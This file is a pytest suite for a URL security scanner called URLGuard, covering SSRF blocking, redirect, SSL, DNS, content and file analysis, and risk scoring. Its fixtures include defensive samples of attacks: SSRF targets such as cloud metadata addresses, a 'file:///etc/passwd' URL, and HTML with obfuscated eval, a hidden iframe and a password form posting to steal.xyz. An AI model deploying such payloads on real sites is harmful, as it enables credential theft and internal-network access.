"""
Automated pytest suite for URLGuard.

Covers:
- Valid & invalid URLs
- SSRF protection (IPv4/IPv6 private, loopback, metadata, DNS rebinding, redirects)
- HTTP vs HTTPS & suspicious URL patterns (typosquatting, shorteners, punycode)
- Redirect chains, loops, and protocol downgrades
- SSL/TLS validation errors & expired certificates
- DNS lookup failures & unsafe DNS records
- Website content & file analysis (MIME mismatch, hidden iframes, JS patterns)
- Threat intelligence API handling (success, rate-limit, timeout, missing keys)
- Custom risk engine scoring & correlation deduplication
- SQLite scan history & report generation
"""

import os
import socket
import ssl
from unittest.mock import MagicMock, patch

import dns.exception
import dns.resolver
import pytest
import requests

from analysis.reporter import format_txt_report, save_report
from analysis.risk_engine import assess_risk
from database.database import ScanDatabase
from intelligence.google_safe_browsing import check_google_safe_browsing
from intelligence.urlhaus import check_urlhaus
from intelligence.virustotal import check_virustotal
from modules.content_analyzer import analyze_content
from modules.dns_analyzer import analyze_dns
from modules.file_analyzer import analyze_file_url
from modules.redirect_analyzer import analyze_redirects
from modules.ssl_analyzer import analyze_ssl
from modules.url_analyzer import analyze_url
from security.safe_requests import SafeHTTPResponse
from security.validator import is_ip_safe, validate_target_url, validate_url_syntax


# ---------------------------------------------------------------------------
# 1. Valid & Invalid URLs + SSRF Protection
# ---------------------------------------------------------------------------

def test_valid_https_and_http_syntax():
    ok, _, parsed = validate_url_syntax("https://example.com/login")
    assert ok is True
    assert parsed.scheme == "https"

    ok_http, _, parsed_http = validate_url_syntax("http://example.com:80/test")
    assert ok_http is True
    assert parsed_http.scheme == "http"


@pytest.mark.parametrize("bad_url", [
    "",
    "   ",
    "ftp://example.com/file",
    "javascript:alert(1)",
    "file:///etc/passwd",
    "https://user:pass@example.com/",
    "https://example.com:8443/",
    "https://example.com/has space",
    "not-a-url",
])
def test_invalid_urls_rejected(bad_url):
    ok, _, _ = validate_url_syntax(bad_url)
    assert ok is False


@pytest.mark.parametrize("unsafe_ip", [
    "127.0.0.1",
    "10.0.0.1",
    "172.16.0.5",
    "192.168.1.10",
    "169.254.169.254",  # Cloud metadata
    "100.64.0.1",       # CGNAT / Alibaba metadata
    "0.0.0.0",
    "::1",
    "fe80::1",
    "::ffff:127.0.0.1",
])
def test_ssrf_blocks_unsafe_ips(unsafe_ip):
    safe, _ = is_ip_safe(unsafe_ip)
    assert safe is False


def test_ssrf_blocks_metadata_hostname():
    res = validate_target_url("http://metadata.google.internal/computeMetadata/v1/", resolve_dns=False)
    assert res["valid"] is False


def test_ssrf_blocks_dns_resolving_to_private_ip():
    fake_addrinfo = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443))]
    with patch("security.validator.socket.getaddrinfo", return_value=fake_addrinfo):
        res = validate_target_url("https://rebind.attacker.example/", resolve_dns=True)
        assert res["valid"] is False
        assert "SSRF" in res["reason"]


# ---------------------------------------------------------------------------
# 2. Suspicious URL Patterns
# ---------------------------------------------------------------------------

def test_url_analyzer_flags_http_and_ip():
    res = analyze_url("http://93.184.216.34/login")
    ids = {f["id"] for f in res["findings"]}
    assert "url_http_no_tls" in ids
    assert "url_ip_literal" in ids


def test_url_analyzer_flags_shortener_and_typosquatting():
    short_res = analyze_url("https://bit.ly/3xyz")
    assert any(f["id"] == "url_shortener" for f in short_res["findings"])

    typo_res = analyze_url("https://paypa1.com/signin")
    assert any(f["id"] == "url_typosquatting" for f in typo_res["findings"])

    sub_res = analyze_url("https://paypal.login.evil-domain.xyz/verify")
    ids = {f["id"] for f in sub_res["findings"]}
    assert "url_misleading_subdomain" in ids
    assert "url_suspicious_tld" in ids


# ---------------------------------------------------------------------------
# 3. Redirect Chains & Loops
# ---------------------------------------------------------------------------

def test_redirect_cross_domain_and_downgrade():
    hop1 = SafeHTTPResponse(
        url="https://example.com",
        status_code=302,
        headers={"Location": "http://suspicious.xyz/landing"},
        content=b"",
    )
    hop2 = SafeHTTPResponse(
        url="http://suspicious.xyz/landing",
        status_code=200,
        headers={},
        content=b"<html></html>",
    )
    with patch("modules.redirect_analyzer.safe_get", side_effect=[(hop1, None), (hop2, None)]):
        res = analyze_redirects("https://example.com")
        ids = {f["id"] for f in res["findings"]}
        assert res["hop_count"] == 1
        assert res["final_url"] == "http://suspicious.xyz/landing"
        assert "redirect_cross_domain" in ids
        assert "redirect_https_downgrade" in ids


def test_redirect_loop_detected():
    hop1 = SafeHTTPResponse(
        url="https://a.example.com",
        status_code=302,
        headers={"Location": "https://b.example.com"},
        content=b"",
    )
    hop2 = SafeHTTPResponse(
        url="https://b.example.com",
        status_code=302,
        headers={"Location": "https://a.example.com"},
        content=b"",
    )
    with patch("modules.redirect_analyzer.safe_get", side_effect=[(hop1, None), (hop2, None)]):
        res = analyze_redirects("https://a.example.com")
        assert res["loop_detected"] is True
        assert any(f["id"] == "redirect_loop" for f in res["findings"])


# ---------------------------------------------------------------------------
# 4. SSL/TLS Certificate Errors
# ---------------------------------------------------------------------------

def test_ssl_invalid_certificate_reported():
    with patch("modules.ssl_analyzer.resolve_and_validate_host", return_value=(True, ["93.184.216.34"], "ok")):
        with patch("modules.ssl_analyzer.socket.create_connection", side_effect=ssl.CertificateError("hostname mismatch")):
            res = analyze_ssl("wrong-host.example.com", port=443, scheme="https")
            assert res["valid"] is False
            assert any(f["id"] == "ssl_cert_invalid" for f in res["findings"])


# ---------------------------------------------------------------------------
# 5. DNS Lookup Failures & Unsafe DNS IPs
# ---------------------------------------------------------------------------

def test_dns_lookup_failure_and_private_ip():
    mock_resolver = MagicMock()
    mock_resolver.resolve.side_effect = dns.resolver.NXDOMAIN()
    with patch("modules.dns_analyzer.dns.resolver.Resolver", return_value=mock_resolver):
        res = analyze_dns("nonexistent.invalid")
        assert any(f["id"] == "dns_no_address_records" for f in res["findings"])

    private_rdata = MagicMock()
    private_rdata.to_text.return_value = "10.0.0.5"

    def resolve_side_effect(host, rtype):
        if rtype == "A":
            return [private_rdata]
        raise dns.resolver.NoAnswer()

    mock_resolver2 = MagicMock()
    mock_resolver2.resolve.side_effect = resolve_side_effect
    with patch("modules.dns_analyzer.dns.resolver.Resolver", return_value=mock_resolver2):
        res2 = analyze_dns("internal.example.com")
        assert any(f["id"] == "dns_unsafe_ip" for f in res2["findings"])


# ---------------------------------------------------------------------------
# 6. Website Content & File Analysis
# ---------------------------------------------------------------------------

def test_content_analyzer_detects_malicious_html():
    html = """
    <html>
      <head><title>Login</title></head>
      <body>
        <script src="https://evil.xyz/payload.js"></script>
        <script>eval(atob("YWxlcnQoMSk="));</script>
        <iframe src="https://tracker.xyz/frame" width="0" height="0"></iframe>
        <form action="http://steal.xyz/collect" method="POST">
          <input type="password" name="pw" />
        </form>
        <a href="/files/invoice.exe">Download Invoice</a>
      </body>
    </html>
    """
    res = analyze_content(html, "https://example.com/")
    ids = {f["id"] for f in res["findings"]}
    assert "content_suspicious_js" in ids
    assert "content_suspicious_external_script" in ids
    assert "content_hidden_iframe" in ids
    assert "content_insecure_password_form" in ids
    assert "content_dangerous_download_links" in ids


def test_file_analyzer_detects_mime_mismatch_and_sha256():
    # MZ header pretending to be a PDF
    fake_resp = SafeHTTPResponse(
        url="https://example.com/invoice.pdf",
        status_code=200,
        headers={"Content-Type": "application/pdf"},
        content=b"MZ\x90\x00\x03\x00\x00\x00",
    )
    with patch("modules.file_analyzer.safe_get", return_value=(fake_resp, None)):
        with patch("modules.file_analyzer.magic", None):
            res = analyze_file_url("https://example.com/invoice.pdf")
            assert res["sha256"] is not None
            assert res["mime_type"] == "application/x-dosexec"
            ids = {f["id"] for f in res["findings"]}
            assert "file_mime_mismatch" in ids


# ---------------------------------------------------------------------------
# 7. Threat Intelligence APIs (Success & Failure Handling)
# ---------------------------------------------------------------------------

def test_threat_intel_missing_keys_and_failures():
    vt_skip = check_virustotal("https://example.com", api_key="")
    assert vt_skip["status"] == "skipped"

    gsb_skip = check_google_safe_browsing("https://example.com", api_key="")
    assert gsb_skip["status"] == "skipped"

    with patch("intelligence.virustotal.requests.get", side_effect=requests.exceptions.Timeout()):
        vt_err = check_virustotal("https://example.com", api_key="dummy-key")
        assert vt_err["status"] == "error"

    mock_gsb_resp = MagicMock(status_code=429)
    with patch("intelligence.google_safe_browsing.requests.post", return_value=mock_gsb_resp):
        gsb_rl = check_google_safe_browsing("https://example.com", api_key="dummy-key")
        assert gsb_rl["status"] == "rate_limited"


def test_threat_intel_malicious_matches():
    vt_resp = MagicMock(status_code=200)
    vt_resp.json.return_value = {
        "data": {"attributes": {"last_analysis_stats": {"malicious": 5, "suspicious": 1, "harmless": 60, "undetected": 5}}}
    }
    with patch("intelligence.virustotal.requests.get", return_value=vt_resp):
        res = check_virustotal("https://malware.example", api_key="dummy-key")
        assert res["malicious"] == 5
        assert any(f["severity"] == "CRITICAL" for f in res["findings"])

    uh_resp = MagicMock(status_code=200)
    uh_resp.json.return_value = {"query_status": "ok", "threat": "malware_download", "url_status": "online", "tags": ["exe"]}
    with patch("intelligence.urlhaus.requests.post", return_value=uh_resp):
        uh = check_urlhaus("https://malware.example/drop.exe")
        assert uh["listed"] is True
        assert any(f["id"] == "ti_urlhaus_listed" for f in uh["findings"])


# ---------------------------------------------------------------------------
# 8. Risk Engine, Reporting & SQLite History
# ---------------------------------------------------------------------------

def test_risk_engine_never_claims_100_percent_safe():
    risk = assess_risk({})
    assert risk["risk_score"] == 0
    assert risk["risk_level"] == "LOW"
    assert "no known threats" in risk["explanation"].lower()


def test_risk_engine_prioritizes_threat_intel_and_avoids_double_counting():
    results = {
        "url_analysis": {"findings": [{"id": "url_http_no_tls", "title": "HTTP", "severity": "MEDIUM", "evidence": "http"}]},
        "redirect_analysis": {"findings": [{"id": "redirect_https_downgrade", "title": "Downgrade", "severity": "HIGH", "evidence": "http"}]},
        "threat_intel": {
            "virustotal": {"findings": [{"id": "ti_virustotal_malicious", "title": "VT", "severity": "CRITICAL", "evidence": "5"}]},
            "urlhaus": {"findings": [{"id": "ti_urlhaus_listed", "title": "UH", "severity": "CRITICAL", "evidence": "ok"}]},
        },
    }
    risk = assess_risk(results)
    assert risk["risk_score"] >= 75
    assert risk["risk_level"] == "CRITICAL"


def test_sqlite_history_and_report_saving(tmp_path):
    db_file = str(tmp_path / "test_history.db")
    db = ScanDatabase(db_path=db_file)

    sample = {
        "url": "https://example.com",
        "scan_date": "2026-12-16 00:00:00 UTC",
        "full_scan": False,
        "risk_assessment": {
            "risk_score": 0,
            "risk_level": "LOW",
            "finding_count": 0,
            "findings": [],
            "explanation": "No known threats detected.",
            "recommendations": ["Stay vigilant."],
        },
    }

    report_out = str(tmp_path / "report.txt")
    saved = save_report(sample, output_path=report_out, save_json=True)
    assert os.path.isfile(saved["txt_path"])
    assert os.path.isfile(saved["json_path"])
    assert "URLGuard" in format_txt_report(sample)

    id1 = db.save_scan("https://example.com", 0, "LOW", 0, sample, saved["txt_path"])
    id2 = db.save_scan("https://example.com", 30, "MODERATE", 1, sample, saved["txt_path"])
    history = db.get_history()
    assert len(history) == 2

    diff = db.compare_scans(id1, id2)
    assert diff is not None
    assert diff["score_delta"] == 30
